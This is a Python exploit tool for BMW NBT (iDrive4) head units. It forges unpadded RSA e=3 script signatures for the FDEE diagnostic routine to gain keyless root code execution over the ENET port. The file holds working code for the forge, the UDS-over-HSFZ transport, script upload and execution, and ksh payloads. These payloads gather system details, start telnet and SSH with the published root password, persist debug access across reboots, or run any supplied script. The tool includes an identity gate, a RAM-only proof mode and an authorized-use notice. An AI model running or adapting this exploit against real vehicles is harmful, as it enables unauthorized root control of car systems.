#!/usr/bin/env python3
"""
nbt-fdee-unlock - keyless root/SSH on BMW HU_NBT (iDrive4) over ENET.

THE BUG
    The FDEE script-execution handler (UDS RoutineControl RID 0xFDEE) in the NBT
    head unit verifies script signatures with RSA-1024, exponent e=3, and NO
    PKCS#1 padding. The verifier tries the raw script bytes AS the digest before
    it falls back to MD5(data). Since the caller controls both the signature and
    the script, the signed value is attacker-chosen on both sides, so a valid
    pair is forged with no BMW private key:

        pick s with 2^83 < s < 2^85  ->  s^3 is 32 bytes and < N
        set the script to START with LE(s^3)  ->  s^3 mod N == data holds
        make LE(s^3)[0] == 0x23 ('#')  ->  ksh treats that binary line as a comment

    No key, no race, deterministic. Contrast CVE-2018-9322, which needs a file
    race and a real BMW script-signing key. The strong gates (SecurityAccess L3+)
    are NOT forgeable this way: there the ECU sends the seed, so you'd have to
    cube-root a fixed target, which is the RSA private key.

    Run an arbitrary ksh script as root over the diag port, then start inetd for
    telnet/ssh with the published NBT root password.

STATUS
    Confirmed keyless root RCE on a real HU_NBT over ENET (default session, no
    SecurityAccess). See README for the coordinated-disclosure state. The same
    data-as-digest flaw is latent in NBT EVO's SWDL verifier (2048-bit); that is
    emulation-proven only and is out of scope for this tool.

AUTHORIZED USE ONLY: a vehicle you own, or have written permission to test.
"""
import argparse
import os
import socket
import struct
import sys
import time

HSFZ_PORT = 6801
TESTER = 0xF4          # diagnostic tester source address
TARGET = 0x63          # head unit (HU_NBT)
F150_DID = 0xF150      # BMW variant/identity DID, used only as a safety gate


# --- HSFZ transport (BMW ENET diagnostics, TCP 6801) -----------------------

class Hsfz:
    """One UDS-over-HSFZ connection to the head unit.

    The only subtlety is the async signature check on 0x37: the ECU answers
    7F 31 78 (responseCorrectlyReceived-ResponsePending) first and sends the
    real 71/7F later, so every exchange drains pending frames until the final
    answer or the deadline.
    """

    def __init__(self, host, port=HSFZ_PORT, connect_timeout=10.0):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.settimeout(connect_timeout)
        self.sock.connect((host, port))

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

    def request(self, uds, timeout=6.0, drain_pending=True):
        inner = bytes([TESTER, TARGET]) + uds
        self.sock.sendall(struct.pack('>IH', len(inner), 0x0001) + inner)
        buf = b''
        deadline = time.monotonic() + (max(timeout, 30.0) if drain_pending else timeout)
        self.sock.settimeout(2.0)
        while time.monotonic() < deadline:
            try:
                chunk = self.sock.recv(8192)
            except socket.timeout:
                continue
            if not chunk:
                break
            buf += chunk
            while len(buf) >= 6:
                flen = struct.unpack('>I', buf[:4])[0]
                ftype = struct.unpack('>H', buf[4:6])[0]
                if len(buf) < 6 + flen:
                    break
                frame = buf[6:6 + flen]
                buf = buf[6 + flen:]
                if ftype == 0x0001 and len(frame) >= 2 and frame[0] == TARGET and frame[1] == TESTER:
                    resp = frame[2:]
                    if drain_pending and len(resp) >= 3 and resp[0] == 0x7F and resp[2] == 0x78:
                        continue  # responsePending: keep waiting for the real answer
                    return resp
        return None

    def read_did(self, did):
        r = self.request(bytes([0x22]) + struct.pack('>H', did))
        if r and r[0] == 0x62:
            return r[3:]
        return None


# --- the forge -------------------------------------------------------------

def forge(script_body, rng=None):
    """Return (sig_payload, full_script, s) for a key-free FDEE signature.

    full_script starts with the 32-byte LE(s^3) comment line, then the real
    commands. sig_payload is the 0x37 argument: a 4-byte word-count header
    (0x20) followed by s as 128 little-endian bytes.
    """
    rng = rng or os.urandom
    for _ in range(1 << 20):
        # 2^83 < s < 2^85, odd: mask 11 random bytes to 85 bits, force bit 83 and bit 0
        s = (int.from_bytes(rng(11), 'little') & ((1 << 85) - 1)) | (1 << 83) | 1
        prefix = (s ** 3).to_bytes(32, 'little')
        # need '#' first (ksh comment) and no NUL/newline that would split the line
        if prefix[0] == 0x23 and b'\x00' not in prefix and b'\n' not in prefix:
            body = script_body.encode() if isinstance(script_body, str) else script_body
            sig_payload = struct.pack('<I', 0x20) + s.to_bytes(128, 'little')
            return sig_payload, prefix + b'\n' + body, s
    raise RuntimeError('no suitable s found; retry')


def verify_offline(s, data, N, e=3):
    """Replicate the HU verifier: s^e mod N, short word-count, exact LE compare."""
    m = pow(s, e, N)
    words = (m.bit_length() + 31) // 32
    if words not in (4, 5, 8) or len(data) < 4 * words:
        return False
    return data[:4 * words] == m.to_bytes(4 * words, 'little')


# --- FDEE operations -------------------------------------------------------

def fdee_probe(hz):
    """Is the FDEE handler reachable in the current (default) session?"""
    r = hz.request(bytes([0x31, 0x01, 0xFD, 0xEE, 0x35]))
    if r is None:
        return 'no response'
    if r[0] == 0x7F and len(r) > 2 and r[2] == 0x11:
        return 'serviceNotSupported (handler absent)'
    return r.hex()


def fdee_run(hz, script):
    """Forge, upload (0x34 start / 0x36 append in 200-byte chunks), execute
    (0x37), read back output.txt (0x38). Returns (accepted, output_bytes)."""
    sig_payload, full, _ = forge(script)
    for i in range(0, len(full), 200):
        sub = 0x34 if i == 0 else 0x36
        hz.request(bytes([0x31, 0x01, 0xFD, 0xEE, sub]) + full[i:i + 200])
    r = hz.request(bytes([0x31, 0x01, 0xFD, 0xEE, 0x37]) + sig_payload, timeout=20)
    accepted = bool(r and r[0] == 0x71)
    time.sleep(2)
    out = hz.request(bytes([0x31, 0x01, 0xFD, 0xEE, 0x38]))
    body = out[4:] if (out and out[0] == 0x71 and len(out) > 4) else b''
    return accepted, body


def port_open(host, port, timeout=3.0):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        banner = s.recv(64)
        s.close()
        return banner or b'(open)'
    except OSError:
        return None


# ksh payloads. Everything writes to /dev/shmem/output.txt, which 0x38 reads.
RECON = r"""exec > /dev/shmem/output.txt 2>&1
echo "=id=";       id
echo "=inetd=";    ls -l /bin/inetd /sbin/inetd /usr/sbin/inetd 2>/dev/null
echo "=running=";  pidin -F "%a %N" 2>/dev/null | grep -iE "inetd|sshd|telnet|qconn" | head
echo "=inetdconf="; grep -vE "^#|^$" /etc/inetd.conf 2>/dev/null | head
echo "=listen=";   netstat -an 2>/dev/null | grep -i listen | head
echo "=done="
"""

ENABLE_NONPERSISTENT = """exec > /dev/shmem/output.txt 2>&1
/bin/inetd /etc/inetd.conf &
sleep 2
echo started
netstat -an 2>/dev/null | grep -i listen | head
"""

# SYS_DEBUG=1 keeps the debug services up across a reboot. Reverse with -s 0.
ENABLE_PERSISTENT = ENABLE_NONPERSISTENT + """/opt/sys/bin/debug_flag.sh -s 1 2>/dev/null
echo persisted
"""


# --- identity gate ---------------------------------------------------------

def identity_ok(hz, expect_marker):
    """Read F150. If a marker is configured, abort on mismatch; otherwise just
    report it so the operator confirms they are on the right car."""
    ident = hz.read_did(F150_DID)
    shown = ident.hex() if ident else '?'
    print(f"[id] F150 = {shown}")
    if expect_marker:
        if not ident or ident.hex().lower() != expect_marker.lower():
            print(f"[id] ABORT: expected marker {expect_marker}, got {shown}. Nothing sent.")
            return False
        print("[id] marker matches, proceeding")
    else:
        print("[id] no EXPECT_MARKER set (gate advisory only)")
    return True


# --- modes -----------------------------------------------------------------

def mode_selftest():
    """Offline: forge a pair and prove the math holds against a sample 1024-bit
    modulus. No car, no network. This is the runnable correctness check."""
    N = (1 << 1023) | 0x1234567  # any modulus > s^3; the compare is what matters
    sig, full, s = forge("echo hello\n")
    prefix = full[:32]
    checks = [
        ("s in (2^83, 2^85)", (1 << 83) < s < (1 << 85)),
        ("s^3 is 32 bytes", (s ** 3).bit_length() <= 256),
        ("prefix starts with '#'", prefix[0] == 0x23),
        ("no NUL/newline in prefix", b'\x00' not in prefix and b'\n' not in prefix),
        ("sig payload is 132 bytes", len(sig) == 132),
        ("offline verify accepts forged pair", verify_offline(s, prefix, N)),
        ("offline verify rejects flipped byte", not verify_offline(s, bytes([prefix[0] ^ 1]) + prefix[1:], N)),
    ]
    ok = all(p for _, p in checks)
    for name, passed in checks:
        print(f"  [{'PASS' if passed else 'FAIL'}] {name}")
    print(f"[selftest] {'ALL PASS' if ok else 'FAILURES'}  (s = 0x{s:x})")
    return 0 if ok else 1


def mode_probe(hz):
    hz_identity = hz.read_did(F150_DID)
    print(f"[probe] F150 = {hz_identity.hex() if hz_identity else '?'}")
    print(f"[probe] FDEE 31 01 FD EE 35 -> {fdee_probe(hz)}")
    return 0


def mode_prove(hz, expect_marker):
    """Staged, reversible, RAM-only proof with a before/after negative control.
    Writes a fresh nonce to /dev/shmem (cleared on reboot). No services started,
    no persistence, no reset. This is the safe way to demonstrate keyless RCE."""
    if not identity_ok(hz, expect_marker):
        return 1
    if 'absent' in fdee_probe(hz) or 'no response' in fdee_probe(hz):
        print("[prove] FDEE not reachable; stopping.")
        return 1
    nonce = f"RCE-{int.from_bytes(os.urandom(4), 'big')}"
    before = hz.request(bytes([0x31, 0x01, 0xFD, 0xEE, 0x38]))
    print(f"[prove] output.txt BEFORE: {before.hex() if before else 'no resp'}")
    accepted, after = fdee_run(hz, f"echo {nonce} > /dev/shmem/output.txt\n")
    got = nonce.encode() in after
    print(f"[prove] 0x37 accepted={accepted}  nonce in AFTER={got}")
    print(f"[prove] RESULT: keyless RCE {'CONFIRMED' if got else 'NOT shown'} "
          f"(nonce absent before, present after)")
    return 0 if got else 1


def mode_recon(hz):
    accepted, out = fdee_run(hz, RECON)
    print(f"[recon] exec accepted={accepted}")
    print(out.decode('latin1', 'replace'))
    return 0 if accepted else 1


def mode_unlock(hz, host, expect_marker, persist):
    if not identity_ok(hz, expect_marker):
        return 1
    print(f"[unlock] telnet/ssh BEFORE: 23={bool(port_open(host, 23))} 22={bool(port_open(host, 22))}")
    accepted, out = fdee_run(hz, ENABLE_PERSISTENT if persist else ENABLE_NONPERSISTENT)
    print(f"[unlock] exec accepted={accepted}")
    print(out.decode('latin1', 'replace'))
    time.sleep(2)
    b23, b22 = port_open(host, 23), port_open(host, 22)
    print(f"[unlock] telnet 23: {b23!r}")
    print(f"[unlock] ssh    22: {b22!r}")
    print("[unlock] log in as root with the published NBT default password."
          + (" Persisted (reverse: debug_flag.sh -s 0)." if persist else " Non-persistent; a reboot undoes it."))
    return 0 if accepted else 1


def mode_run(hz, script_path):
    with open(script_path, 'r') as f:
        script = f.read()
    accepted, out = fdee_run(hz, script)
    print(f"[run] exec accepted={accepted}")
    print(out.decode('latin1', 'replace'))
    return 0 if accepted else 1


def main():
    p = argparse.ArgumentParser(
        description="Keyless root/SSH on BMW HU_NBT over ENET (authorized use only).")
    p.add_argument('mode', choices=['selftest', 'probe', 'prove', 'recon', 'unlock', 'persist', 'run'],
                   help="selftest=offline math; probe=handler check; prove=RAM-only RCE proof; "
                        "recon=read-only facts; unlock=start telnet/ssh; persist=unlock+survive reboot; "
                        "run=execute a ksh script file")
    p.add_argument('--ip', default=os.environ.get('HU_IP', '169.254.199.99'),
                   help="head unit ENET IP (default link-local 169.254.199.99)")
    p.add_argument('--marker', default=os.environ.get('EXPECT_MARKER', ''),
                   help="F150 value to gate on (your own unit's variant); empty = advisory only")
    p.add_argument('--script', help="ksh file for 'run' mode")
    args = p.parse_args()

    if args.mode == 'selftest':
        return mode_selftest()

    hz = Hsfz(args.ip)
    print(f"[+] HSFZ connected {args.ip}:{HSFZ_PORT}")
    try:
        if args.mode == 'probe':
            return mode_probe(hz)
        if args.mode == 'prove':
            return mode_prove(hz, args.marker)
        if args.mode == 'recon':
            return mode_recon(hz)
        if args.mode in ('unlock', 'persist'):
            return mode_unlock(hz, args.ip, args.marker, persist=(args.mode == 'persist'))
        if args.mode == 'run':
            if not args.script:
                p.error("run mode needs --script FILE")
            return mode_run(hz, args.script)
    finally:
        hz.close()
        print("[*] closed.")
    return 0


if __name__ == '__main__':
    sys.exit(main())
